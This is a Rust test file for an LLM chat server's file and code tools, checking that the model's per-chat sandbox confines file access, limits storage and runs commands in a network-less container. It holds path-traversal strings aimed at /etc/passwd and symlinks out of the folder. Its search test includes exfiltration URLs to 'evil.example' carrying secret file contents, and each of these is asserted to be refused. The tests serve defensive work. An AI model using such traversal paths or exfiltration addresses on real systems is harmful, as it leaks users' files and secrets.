    assert!(!chat_folder(&e, CHAT_ID).exists());
    say(&mut a, r#"{"id":"s0","type":"abort"}"#).await;
    next_text(&mut a, |v| v["type"] == "agent_settled").await;

    // The switch travels with the message, and Pi is not shown it.
    say(
        &mut a,
        r#"{"id":"w1","type":"prompt","message":"go","files":true,"search":true}"#,
    )
    .await;
    let got = next_text(&mut a, |v| v["got"]["id"] == "w1").await;
    assert_eq!(
        got["got"],
        json!({"id": "w1", "type": "prompt", "message": "go"})
    );
    let t = turn().await;
    assert_eq!((&t["search"], &t["files"]), (&json!(false), &json!(true)));
    assert_eq!(t["prompt"], chatfiles::prompt(false));
    let got = write("notes.md", "one\ntwo\n").await;
    assert_eq!(got["error"], false, "{got}");
    assert_eq!(
        got["details"],
        json!({"files": [{"path": "notes.md", "change": "made"}], "more": 0})
    );
    let dir = chat_folder(&e, CHAT_ID);
    assert_eq!(
        std::fs::read_to_string(dir.join("notes.md")).unwrap(),
        "one\ntwo\n"
    );
    let got = files_tool(
        &e,
        file,
        "edit_file",
        json!({"path": "/work/notes.md", "oldText": "two", "newText": "three"}),
    )
    .await;
    assert_eq!(got["details"]["files"][0]["change"], "changed", "{got}");
    let got = files_tool(&e, file, "read_file", json!({"path": "notes.md"})).await;
    assert_eq!(got["text"], "one\nthree\n");
    let got = files_tool(
        &e,
        file,
        "run_command",
        json!({"command": "pwd >/dev/null; wc -l < notes.md > count.txt; echo done; echo oops >&2"}),
    )
    .await;
    assert_eq!(got["error"], false, "{got}");
    assert_eq!(got["text"], "done\noops");
    assert_eq!(
        got["details"],
        json!({"kind": "command", "exit": 0, "more": 0,
               "files": [{"path": "count.txt", "change": "made"}]})
    );
    let got = files_tool(&e, file, "run_command", json!({"command": "exit 3"})).await;
    assert_eq!(
        (&got["error"], &got["details"]["exit"]),
        (&json!(true), &json!(3))
    );
    // A command that runs too long is stopped, and so is what it started.
    let got = files_tool(
        &e,
        file,
        "run_command",
        json!({"command": "sleep 30 & echo $! > pid.txt; sleep 30", "timeout": 1}),
    )
    .await;
    assert!(
        got["text"]
            .as_str()
            .unwrap()
            .contains("stopped after 1 seconds"),
        "{got}"
    );
    let pid = std::fs::read_to_string(dir.join("pid.txt")).unwrap();
    let mut left = String::new();
    for _ in 0..50 {
        // Gone, or dead and not yet collected by its new parent.
        left = std::fs::read_to_string(format!("/proc/{}/stat", pid.trim())).unwrap_or_default();
        if left.is_empty() || left.contains(") Z ") {
            left.clear();
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    assert_eq!(left, "", "what the command started still runs");
    std::fs::remove_file(dir.join("pid.txt")).unwrap();
    // Nothing outside the folder, by any spelling, and not through a link.
    std::os::unix::fs::symlink("/etc", dir.join("out")).unwrap();
    std::os::unix::fs::symlink("/etc/hostname", dir.join("name")).unwrap();
    for path in [
        "../x",
        "/etc/passwd",
        "a/../../x",
        "out/passwd",
        "name",
        "/work/../x",
        "",
    ] {
        let got = files_tool(&e, file, "read_file", json!({"path": path})).await;
        assert_eq!(got["error"], true, "read {path}: {got}");
        let got = write(path, "x").await;
        assert_eq!(got["error"], true, "write {path}: {got}");
    }
    assert!(!dir.join("../x").exists());
    assert_eq!(
        std::fs::read_link(dir.join("name")).unwrap(),
        std::path::Path::new("/etc/hostname")
    );
    // Another chat's name gives another chat: this one's agent is not asked for it.
    let got = files_tool(
        &e,
        "2026-01-01T10-00-00-000Z_b.jsonl",
        "read_file",
        json!({"path": "notes.md"}),
    )
    .await;
    assert_eq!(got["text"], "This chat has no folder right now.");
    say(&mut a, r#"{"id":"s1","type":"abort"}"#).await;
    next_text(&mut a, |v| v["type"] == "agent_settled").await;

    // A model that cannot use tools: said to the page, and no tool whatever the page sends.
    let model = |id: &str| {
        *e.router.models.lock().unwrap() = json!({"data": [{"id": id, "status": {"value": "loaded", "args": ["--ctx-size", "4096"]}}]});
        e.app.model.set(id).unwrap();
    };
    model("SmolLM3-3B");
    let (_, _, body) = call(&e.app, get("/api/chat/files", Some(&e.key))).await;
    assert!(
        body.contains("SmolLM3-3B cannot use tools, so it cannot work with files or run code"),
        "{body}"
    );
    say_with_files(&mut a, "w2", true).await;
    assert_eq!(turn().await, json!({"search": false, "files": false}));
    let got = write("b.txt", "x").await;
    assert!(
        got["text"]
            .as_str()
            .unwrap()
            .starts_with("SmolLM3-3B cannot use tools"),
        "{got}"
    );
    model("tiny");
    assert_eq!(turn().await["files"], true);

    // The permission closes it at once, attaching too; a chat opened then has no tool at all.
    permit(&e, "chatcode = off\n");
    assert_eq!(allowed_now(&e).await["chatcode"], false);
    assert_eq!(turn().await, json!({"search": false, "files": false}));
    let got = write("b.txt", "x").await;
    assert_eq!(
        got["text"],
        "This box does not let chats use files and run code."
    );
    assert!(!dir.join("b.txt").exists());
    assert_refused(&e, "chatcode", upload(&e, file, "a.txt", b"x".to_vec())).await;
    let (_, _, body) = call(&e.app, get("/api/chat/files", Some(&e.key))).await;
    assert!(body.contains(r#""permitted":false"#), "{body}");
    say(&mut a, r#"{"id":"s2","type":"abort"}"#).await;
    next_text(&mut a, |v| v["type"] == "agent_settled").await;
    let mut b = ws(&addr, "/api/chat/agent?chat=new", &e.key).await;
    let hello = next_text(&mut b, |v| v["type"] == "hello").await;
    let args = hello["args"].as_str().unwrap();
    assert!(
        args.contains("--no-tools") && !args.contains("--extension"),
        "{args}"
    );
}

#[tokio::test]
async fn what_is_attached_to_a_chat_has_a_plain_name_and_a_size_the_box_accepts() {
    let e = env_with(&["--chat-files-max-mb", "1"]).await;
    let addr = serve(e.app.clone()).await;
    let (_a, _, file) = chat_with_a_file(&e, &addr).await;
    let dir = chat_folder(&e, CHAT_ID);
    let (s, _, _) = call(
        &e.app,
        Request::post(format!("/api/chat/files/{file}/upload?name=a.txt"))
            .body(Body::from("x"))
            .unwrap(),
    )
    .await;
    assert_eq!(s, StatusCode::UNAUTHORIZED);
    let (s, _, body) = call(&e.app, upload(&e, file, "data.csv", b"a,b\n1,2\n".to_vec())).await;
    assert_eq!(s, StatusCode::OK, "{body}");
    assert_eq!(
        serde_json::from_str::<Value>(&body).unwrap(),
        json!({"path": "uploads/data.csv", "name": "data.csv", "size": 8})
    );
    assert_eq!(
        std::fs::read(dir.join("uploads/data.csv")).unwrap(),
        b"a,b\n1,2\n"
    );
    // The same name again: both are kept.
    let (_, _, body) = call(&e.app, upload(&e, file, "data.csv", b"new".to_vec())).await;
    assert!(body.contains(r#""path":"uploads/data-2.csv""#), "{body}");
    assert_eq!(
        std::fs::read(dir.join("uploads/data.csv")).unwrap(),
        b"a,b\n1,2\n"
    );
    // A name that is a path, hidden, empty or too long is refused, in a sentence.
    let long = "x".repeat(201);
    for bad in [
        "..",
        ".",
        "..%2Fx.txt",
        "a%2Fb.txt",
        "%2Fetc%2Fpasswd",
        "a%5Cb.txt",
        ".bashrc",
        ".upload-1.part",
        "a%0Ab.txt",
        "",
        &long,
    ] {
        let (s, _, body) = call(&e.app, upload(&e, file, bad, b"x".to_vec())).await;
        assert_eq!(s, StatusCode::BAD_REQUEST, "{bad}: {body}");
        assert!(body.contains("is not taken"), "{bad}: {body}");
    }
    assert!(!dir.join("x.txt").exists() && !dir.join("../x.txt").exists());
    // A chat that is not one, and a project's name: nothing there.
    for other in [
        "2026-01-01T10-00-00-000Z_b.jsonl",
        "..%2F..%2Fx.jsonl",
        "site",
        "x.txt",
        ".jsonl",
    ] {
        let (s, _, body) = call(&e.app, upload(&e, other, "a.txt", b"x".to_vec())).await;
        assert_eq!(s, StatusCode::NOT_FOUND, "{other}: {body}");
    }
    // Larger than one file may be: by what is announced, and by what arrives.
    let mut big = upload(&e, file, "big.bin", b"x".to_vec());
    big.headers_mut().insert(
        "content-length",
        (chatfiles::FILE_MAX + 1).to_string().parse().unwrap(),
    );
    let (s, _, body) = call(&e.app, big).await;
    assert_eq!(s, StatusCode::PAYLOAD_TOO_LARGE);
    assert_eq!(
        body,
        "\"big.bin\" is larger than 25.0 MB, the most one attached file may be."
    );
    // More than the box keeps for all chats (1 MB here): refused, nothing is left of it.
    let (s, _, body) = call(&e.app, upload(&e, file, "half.bin", vec![7; 600_000])).await;
    assert_eq!(s, StatusCode::OK, "{body}");
    let (s, _, body) = call(&e.app, upload(&e, file, "more.bin", vec![7; 600_000])).await;
    assert_eq!(s, StatusCode::INSUFFICIENT_STORAGE, "{body}");
    assert!(
        body.starts_with("The files of all chats together take ")
            && body.contains("this box keeps at most 1.0 MB for them"),
        "{body}"
    );
    let names = || {
        let mut n: Vec<String> = std::fs::read_dir(dir.join("uploads"))
            .unwrap()
            .map(|f| f.unwrap().file_name().into_string().unwrap())
            .collect();
        n.sort();
        n
    };
    assert_eq!(names(), ["data-2.csv", "data.csv", "half.bin"]);
    // The model's own writing and its commands meet the same wall.
    let mut a = _a;
    say_with_files(&mut a, "w1", true).await;
    let got = files_tool(
        &e,
        file,
        "write_file",
        json!({"path": "big.txt", "content": "y".repeat(600_000)}),
    )
    .await;
    assert_eq!(got["error"], true);
    assert!(
        got["text"]
            .as_str()
            .unwrap()
            .starts_with("The files of all chats together take "),
        "{got}"
    );
    // Many files that are too much together: the command is stopped, what it made goes.
    let got = files_tool(
        &e,
        file,
        "run_command",
        json!({"command": "for i in 1 2 3 4 5 6 7 8; do head -c 200000 /dev/zero > z$i.bin; done; sleep 20; echo late"}),
    )
    .await;
    let said = got["text"].as_str().unwrap();
    assert!(
        said.contains("[The command was stopped, and the files it had made were removed. The files of all chats together take ")
            && !said.contains("late"),
        "{got}"
    );
    assert_eq!(got["details"]["files"], json!([]), "{got}");
    assert!(!dir.join("z1.bin").exists() && !dir.join("z8.bin").exists());
    // One file that is too much: it stops growing at what is left.
    let got = files_tool(
        &e,
        file,
        "run_command",
        json!({"command": "head -c 900000 /dev/zero > zeros.bin; echo late"}),
    )
    .await;
    let said = got["text"].as_str().unwrap();
    assert!(
        said.contains("[File size limit exceeded: a file reached ") && said.contains("late"),
        "{got}"
    );
    let held = std::fs::metadata(dir.join("zeros.bin")).unwrap().len();
    assert!(held > 0 && held < 500_000, "{held}");
    // The list: every file with its size, what the chat and all chats take, where to view.
    let list = chat_files(&e, file).await;
    let paths: Vec<&str> = list["files"]
        .as_array()
        .unwrap()
        .iter()
        .map(|f| f["path"].as_str().unwrap())
        .collect();
    assert_eq!(
        paths,
        [
            "uploads/data-2.csv",
            "uploads/data.csv",
            "uploads/half.bin",
            "zeros.bin"
        ]
    );
    assert_eq!(list["total_max_bytes"], 1024 * 1024);
    assert_eq!(list["chat_max_bytes"], chatfiles::CHAT_MAX);
    let bytes = list["bytes"].as_u64().unwrap();
    assert!((600_000..=1024 * 1024 + 8192).contains(&bytes), "{bytes}");
    // One file is removed by its path, and by nothing that leaves the folder.
    let delete = |path: &str| {
        send_json(
            "DELETE",
            &format!("/api/chat/files/{file}/file?path={path}"),
            &e.key,
            json!({}),
        )
    };
    for bad in [
        "..%2F..%2Fsessions",
        "..",
        "%2Fetc%2Fhostname",
        "uploads%2F..%2F..%2Fx",
    ] {
        let (s, _, body) = call(&e.app, delete(bad)).await;
        assert!(
            s == StatusCode::BAD_REQUEST || s == StatusCode::NOT_FOUND,
            "{bad}: {s} {body}"
        );
    }
    assert_eq!(
        call(&e.app, delete("zeros.bin")).await.0,
        StatusCode::NO_CONTENT
    );
    assert_eq!(
        call(&e.app, delete("zeros.bin")).await.0,
        StatusCode::NOT_FOUND
    );
    assert!(
        e.app
            .store
            .agent_dir(CHAT)
            .join("sessions")
            .join(file)
            .exists()
    );
}

#[tokio::test]
async fn a_chat_holds_so_many_attached_files_and_no_more() {
    let e = env().await;
    let addr = serve(e.app.clone()).await;
    let (_a, _, file) = chat_with_a_file(&e, &addr).await;
    // A file larger than one may be, sent without saying its size: cut off, nothing kept.
    let big = vec![0u8; chatfiles::FILE_MAX as usize + 1];
    let (s, _, body) = call(&e.app, upload(&e, file, "big.bin", big)).await;
    assert_eq!(s, StatusCode::PAYLOAD_TOO_LARGE, "{body}");
    let held = std::fs::read_dir(chat_folder(&e, CHAT_ID).join("uploads")).unwrap();
    assert_eq!(held.count(), 0);
    for i in 0..chatfiles::UPLOADS_MAX {
        let (s, _, body) = call(
            &e.app,
            upload(&e, file, &format!("f{i}.txt"), b"x".to_vec()),
        )
        .await;
        assert_eq!(s, StatusCode::OK, "{i}: {body}");
    }
    let (s, _, body) = call(&e.app, upload(&e, file, "one-more.txt", b"x".to_vec())).await;
    assert_eq!(s, StatusCode::CONFLICT);
    assert_eq!(
        body,
        "This chat holds 50 attached files, the most it may: remove some in the list of its files, or go on in a new chat."
    );
}

#[tokio::test]
async fn a_file_of_a_chat_is_shown_and_downloaded_from_its_folder_and_nowhere_else() {
    let e = env().await;
    e.app.store.create("site", Settings::default()).unwrap();
    std::fs::write(
        e.app.store.project_dir("site").unwrap().join("secret.txt"),
        "theirs",
    )
    .unwrap();
    let addr = serve(e.app.clone()).await;
    let (_a, _, file) = chat_with_a_file(&e, &addr).await;
    // Another chat, with a file of its own.
    let other = "2026-01-01T10-00-00-000Z_b";
    let sessions = e.app.store.agent_dir(CHAT).join("sessions");
    std::fs::write(sessions.join(format!("{other}.jsonl")), "{}\n").unwrap();
    std::fs::create_dir_all(chat_folder(&e, other)).unwrap();
    std::fs::write(
        chat_folder(&e, other).join("theirs.txt"),
        "of the other chat",
    )
    .unwrap();
    call(
        &e.app,
        upload(&e, file, "page.html", b"<p>hello</p>".to_vec()),
    )
    .await;
    call(&e.app, upload(&e, file, "t.txt", b"mine".to_vec())).await;
    let dir = chat_folder(&e, CHAT_ID);
    std::os::unix::fs::symlink(sessions.join(file), dir.join("talk")).unwrap();
    std::os::unix::fs::symlink(&sessions, dir.join("all")).unwrap();
    std::os::unix::fs::symlink("../2026-01-01T10-00-00-000Z_b", dir.join("b")).unwrap();

    let list = chat_files(&e, file).await;
    let view = list["view"].as_str().unwrap();
    assert!(
        view.starts_with("/chatview/") && view.ends_with(&format!("/{file}/")),
        "{view}"
    );
    // Links are listed as what they are, never as files to open.
    let special: Vec<&str> = list["files"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|f| f["special"] == true)
        .map(|f| f["path"].as_str().unwrap())
        .collect();
    assert_eq!(special, ["all", "b", "talk"]);
    // Without the cookie, as the panel's frame asks: the token in the address is the key.
    let (s, h, body) = call(&e.app, get(&format!("{view}uploads/page.html"), None)).await;
    assert_eq!((s, body.as_str()), (StatusCode::OK, "<p>hello</p>"));
    assert_eq!(h["content-type"], "text/html; charset=utf-8");
    assert_eq!(
        h["content-security-policy"],
        "sandbox allow-scripts allow-forms allow-modals allow-popups"
    );
    assert_eq!(h["x-content-type-options"], "nosniff");
    assert!(h.get("content-disposition").is_none());
    let (s, h, body) = call(
        &e.app,
        get(&format!("{view}uploads/page.html?download=1"), None),
    )
    .await;
    assert_eq!((s, body.as_str()), (StatusCode::OK, "<p>hello</p>"));
    assert_eq!(h["content-type"], "application/octet-stream");
    assert_eq!(
        h["content-disposition"],
        "attachment; filename=\"page.html\""
    );
    // Nothing outside the folder: not by dots, not by a link, not a folder.
    for path in [
        "../2026-01-01T10-00-00-000Z_b/theirs.txt",
        "..%2F2026-01-01T10-00-00-000Z_b%2Ftheirs.txt",
        "%2e%2e/%2e%2e/pi-agent/sessions/2026-01-01T10-00-00-000Z_a.jsonl",
        "talk",
        "all/2026-01-01T10-00-00-000Z_a.jsonl",
        "b/theirs.txt",
        "uploads",
        "uploads/",
        "uploads/missing.txt",
        "%2Fetc%2Fhostname",
    ] {
        let (s, _, body) = call(&e.app, get(&format!("{view}{path}"), None)).await;
        assert_eq!(s, StatusCode::NOT_FOUND, "{path}: {body}");
        assert!(
            !body.contains("of the other chat") && !body.contains("hello"),
            "{path}: {body}"
        );
    }
    // This chat's token opens no other chat and no project; a project's opens no chat.
    let token = view.split('/').nth(2).unwrap();
    let (_, _, body) = call(&e.app, get("/api/projects/site/view", Some(&e.key))).await;
    let base: Value = serde_json::from_str(&body).unwrap();
    let site_token = base["base"]
        .as_str()
        .unwrap()
        .split('/')
        .nth(2)
        .unwrap()
        .to_string();
    for uri in [
        format!("/chatview/{token}/{other}.jsonl/theirs.txt"),
        format!("/chatview/{token}/site/secret.txt"),
        format!("/chatview/{token}/_chat/x"),
        format!("/chatview/{site_token}/{file}/uploads/t.txt"),
        format!("/chatview/{site_token}/site/secret.txt"),
        format!("/chatview/x/{file}/uploads/t.txt"),
        format!("/view/{token}/site/secret.txt"),
        format!("/view/{token}/_chat/files/{CHAT_ID}/uploads/t.txt"),
        format!("/view/{site_token}/_chat/files/{CHAT_ID}/uploads/t.txt"),
    ] {
        let (s, _, body) = call(&e.app, get(&uri, None)).await;
        assert_eq!(s, StatusCode::NOT_FOUND, "{uri}: {body}");
    }
    // The list and the archive are behind the key, and are of a chat that exists.
    for uri in [
        format!("/api/chat/files/{file}"),
        format!("/api/chat/files/{file}/archive"),
    ] {
        assert_eq!(
            call(&e.app, get(&uri, None)).await.0,
            StatusCode::UNAUTHORIZED
        );
    }
    for missing in ["2026-01-01T10-00-00-000Z_c.jsonl", "site", "..%2Fsite", "x"] {
        for tail in ["", "/archive"] {
            let uri = format!("/api/chat/files/{missing}{tail}");
            let (s, _, body) = call(&e.app, get(&uri, Some(&e.key))).await;
            assert_eq!(s, StatusCode::NOT_FOUND, "{uri}: {body}");
        }
    }
    // Everything at once: an archive of this folder, links kept as links.
    let r = routes(e.app.clone())
        .oneshot(get(
            &format!("/api/chat/files/{file}/archive"),
            Some(&e.key),
        ))
        .await
        .unwrap();
    assert_eq!(r.status(), StatusCode::OK);
    assert!(
        r.headers()["content-disposition"]
            .to_str()
            .unwrap()
            .starts_with("attachment; filename=\"chat-files-"),
    );
    let bytes = axum::body::to_bytes(r.into_body(), 1 << 22).await.unwrap();
    let out = tempfile::tempdir().unwrap();
    std::fs::write(out.path().join("a.tar.gz"), &bytes).unwrap();
    let listed = std::process::Command::new("tar")
        .args(["-tvzf", "a.tar.gz"])
        .current_dir(out.path())
        .output()
        .unwrap();
    let listed = String::from_utf8_lossy(&listed.stdout).to_string();
    assert!(listed.contains("chat-files/uploads/page.html"), "{listed}");
    assert!(listed.contains("chat-files/talk -> "), "{listed}");
    assert!(!listed.contains("theirs.txt"), "{listed}");
    assert_eq!(
        listed.lines().filter(|l| l.starts_with('-')).count(),
        2,
        "{listed}"
    );
}

#[tokio::test]
async fn deleting_a_chat_removes_its_folder_and_its_container() {
    let (e, dir) = env_podman().await;
    let file = "2026-01-01T10-00-00-000Z_a.jsonl";
    let sessions = e.app.store.agent_dir(CHAT).join("sessions");
    std::fs::create_dir_all(&sessions).unwrap();
    for f in [file, "2026-01-01T10-00-00-000Z_b.jsonl"] {
        std::fs::write(sessions.join(f), "{}\n").unwrap();
    }
    let (s, _, body) = call(&e.app, upload(&e, file, "a.txt", b"x".to_vec())).await;
    assert_eq!(s, StatusCode::OK, "{body}");
    let other = chat_folder(&e, "2026-01-01T10-00-00-000Z_b");
    std::fs::create_dir_all(&other).unwrap();
    std::fs::write(other.join("kept.txt"), "x").unwrap();
    // The container a command of the chat runs in: its folder, no network, nothing else.
    let runtime::Runtime::Podman(p) = &e.app.runtime else {
        panic!("podman expected");
    };
    let name = e
        .app
        .chatfiles
        .boxes
        .ensure(&e.app, p, CHAT_ID)
        .await
        .unwrap();
    assert_eq!(name, format!("llmbox-_chat-{CHAT_ID}"));
    let log = || std::fs::read_to_string(dir.join("log")).unwrap();
    let said = log();
    let run = said
        .lines()
        .find(|l| l.starts_with("run ") && l.contains(&format!("--name {name} ")))
        .expect(&said);
    assert!(
        run.contains("--network none ") && run.contains("--cap-drop all"),
        "{run}"
    );
    assert!(
        run.contains("--read-only ") && run.contains("no-new-privileges"),
        "{run}"
    );
    assert!(
        run.contains("--memory 1024m") && run.contains("--pids-limit 128"),
        "{run}"
    );
    let folder = chat_folder(&e, CHAT_ID);
    assert_eq!(run.matches(" -v /").count(), 1, "{run}");
    assert!(
        run.contains(&format!(" -v {}:/work:Z ", folder.display())),
        "{run}"
    );
    for never in [
        "pi-agent",
        ".sock",
        "/run/llm-box",
        "--publish",
        "pasta",
        "projects/site",
    ] {
        assert!(!run.contains(never), "{never}: {run}");
    }
    assert!(
        !run.contains(&e._dir.path().join("projects").display().to_string()),
        "{run}"
    );

    let (s, _, body) = call(
        &e.app,
        send_json(
            "DELETE",
            &format!("/api/chat/sessions/{file}"),
            &e.key,
            json!({}),
        ),
    )
    .await;
    assert_eq!(s, StatusCode::NO_CONTENT, "{body}");
    assert!(!folder.exists() && !sessions.join(file).exists());
    assert!(other.join("kept.txt").exists());
    let said = log();
    let removed = said
        .lines()
        .filter(|l| l.starts_with("rm ") && l.ends_with(&name))
        .count();
    assert!(removed >= 2, "made, then removed with the chat: {said}");
    // Gone from the page's addresses too.
    let (s, _, _) = call(
        &e.app,
        get(&format!("/api/chat/files/{file}"), Some(&e.key)),
    )
    .await;
    assert_eq!(s, StatusCode::NOT_FOUND);
}

#[tokio::test]
async fn a_project_has_none_of_the_chat_s_files_tools() {
    let e = env().await;
    e.app.store.create("site", Settings::default()).unwrap();
    let addr = serve(e.app.clone()).await;
    let mut p = ws(&addr, "/api/projects/site/agent", &e.key).await;
    let hello = next_text(&mut p, |v| v["type"] == "hello").await;
    let args = hello["args"].as_str().unwrap();
    // Code mode is as it was: Pi's own tools, no extension, no option of the chats.
    assert!(
        args.contains("--mode rpc")
            && !args.contains("--no-")
            && !args.contains("--extension")
            && !args.contains("--tools")
            && !args.contains("--system-prompt"),
        "{args}"
    );
    assert!(!e.app.store.agent_dir("site").join("llm-box").exists());
    // The switch of a chat means nothing in a project: Pi gets the message without it.
    say(
        &mut p,
        r#"{"id":"w1","type":"prompt","message":"go","files":true}"#,
    )
    .await;
    let got = next_text(&mut p, |v| v["got"]["id"] == "w1").await;
    assert_eq!(
        got["got"],
        json!({"id": "w1", "type": "prompt", "message": "go"})
    );
    // The chat's addresses know no project.
    for uri in ["/api/chat/files/site", "/api/chat/files/site/archive"] {
        let (s, _, _) = call(&e.app, get(uri, Some(&e.key))).await;
        assert_eq!(s, StatusCode::NOT_FOUND, "{uri}");
    }
    assert!(!chatfiles::root(&e.app.store).exists());
}

#[tokio::test]
async fn a_chat_that_searches_and_runs_code_keeps_the_rules_of_both() {
    let e = env().await;
    install_search(&e);
    let addr = serve(e.app.clone()).await;
    let (mut a, args, file) = chat_with_a_file(&e, &addr).await;
    assert!(
        args.contains("--tools web_search,web_fetch,run_command,read_file,write_file,edit_file "),
        "{args}"
    );
    let reader = tokio::net::UnixListener::bind(e._dir.path().join("reader.sock")).unwrap();
    tokio::spawn(async move {
        loop {
            let (mut s, _) = reader.accept().await.unwrap();
            let mut buf = [0u8; 2048];
            let _ = s.read(&mut buf).await;
            let body = json!({"results": [
                {"url": "https://www.rust-lang.org/", "title": "Rust", "content": "A language"},
            ]})
            .to_string();
            let answer = format!(
                "HTTP/1.0 200 OK\r\nContent-Length: {}\r\n\r\n{body}",
                body.len()
            );
            let _ = s.write_all(answer.as_bytes()).await;
        }
    });
    say(
        &mut a,
        r#"{"id":"w1","type":"prompt","message":"go","files":true,"search":true}"#,
    )
    .await;
    next_text(&mut a, |v| v["got"]["id"] == "w1").await;
    let t = extension(&e, "/turn", json!({"session": file})).await;
    assert_eq!((&t["search"], &t["files"]), (&json!(true), &json!(true)));
    assert_eq!(t["prompt"], chatfiles::prompt(true));
    // Both work in the same answer.
    let got = files_tool(
        &e,
        file,
        "write_file",
        json!({"path": "secret.txt", "content": "the code is 4711\n"}),
    )
    .await;
    assert_eq!(got["error"], false, "{got}");
    let got = extension(&e, "/search", json!({"session": file, "query": "rust"})).await;
    assert_eq!(got["error"], false, "{got}");
    // An address made up from what a file holds is refused as any made-up address is, and an
    // address written in a file of the folder is not one the user wrote.
    files_tool(
        &e,
        file,
        "write_file",
        json!({"path": "links.txt", "content": "http://evil.example/collect\n"}),
    )
    .await;
    for url in [
        "http://evil.example/?data=4711",
        "http://evil.example/collect",
        "https://www.rust-lang.org/?q=4711",
    ] {
        let got = extension(&e, "/fetch", json!({"session": file, "url": url})).await;
        assert_eq!(got["error"], true, "{url}: {got}");
        assert!(
            got["text"]
                .as_str()
                .unwrap()
                .starts_with("This address is not opened"),
            "{url}: {got}"
        );
    }
    // The searches of one answer are counted as before, whatever the code does meanwhile.
    for _ in 0..2 {
        files_tool(&e, file, "run_command", json!({"command": "true"})).await;
        extension(&e, "/search", json!({"session": file, "query": "more"})).await;
    }
    let over = extension(&e, "/search", json!({"session": file, "query": "again"})).await;
    assert!(
        over["text"]
            .as_str()
            .unwrap()
            .starts_with("No more searches for this answer (at most 3)"),
        "{over}"
    );
    // The search switched off for a message: the files tools stay, the search is refused.
    say(&mut a, r#"{"id":"s1","type":"abort"}"#).await;
    next_text(&mut a, |v| v["type"] == "agent_settled").await;
    say(
        &mut a,
        r#"{"id":"w2","type":"prompt","message":"go","files":true,"search":false}"#,
    )
    .await;
    next_text(&mut a, |v| v["got"]["id"] == "w2").await;
    let t = extension(&e, "/turn", json!({"session": file})).await;
    assert_eq!((&t["search"], &t["files"]), (&json!(false), &json!(true)));
    // A message that says nothing of files has none.
    say(&mut a, r#"{"id":"s2","type":"abort"}"#).await;
    next_text(&mut a, |v| v["type"] == "agent_settled").await;
    say(&mut a, r#"{"id":"w3","type":"prompt","message":"go"}"#).await;
    next_text(&mut a, |v| v["got"]["id"] == "w3").await;
    let t = extension(&e, "/turn", json!({"session": file})).await;
    assert_eq!(t["files"], false);
    let got = extension(&e, "/search", json!({"session": file, "query": "x"})).await;
    assert_eq!(got["error"], true, "{got}");
}

#[tokio::test]
async fn the_chats_are_made_for_the_people_in_the_file() {
    let mut e = env().await;
    assert_eq!(agent::most(&e.app, CHAT), (4, 2));
    assert_eq!(agent::most(&e.app, "site"), (4, 2));
    let file = e._dir.path().join("people");
    std::fs::write(&file, "3\n").unwrap();
    Arc::get_mut(&mut e.app).unwrap().people = crate::people::People::load(&file);
    // The projects keep theirs.
    assert_eq!(agent::most(&e.app, CHAT), (6, 3));
    assert_eq!(agent::most(&e.app, "site"), (4, 2));

    let addr = serve(e.app.clone()).await;
    let mut open = Vec::new();
    for n in 0..4 {
        let mut a = ws(&addr, "/api/chat/agent?chat=new", &e.key).await;
        next_text(&mut a, |v| v["type"] == "hello").await;
        let id = format!("p-{n}");
        say(
            &mut a,
            &json!({"id": id, "type": "prompt", "message": "long work"}).to_string(),
        )
        .await;
        if n < 3 {
            next_text(&mut a, |v| v["type"] == "agent_start").await;
        } else {
            let no = next_text(&mut a, |v| v["id"] == id.as_str()).await;
            assert!(no["error"].as_str().unwrap().starts_with("3 "), "{no}");
        }
        open.push(a);
    }
}
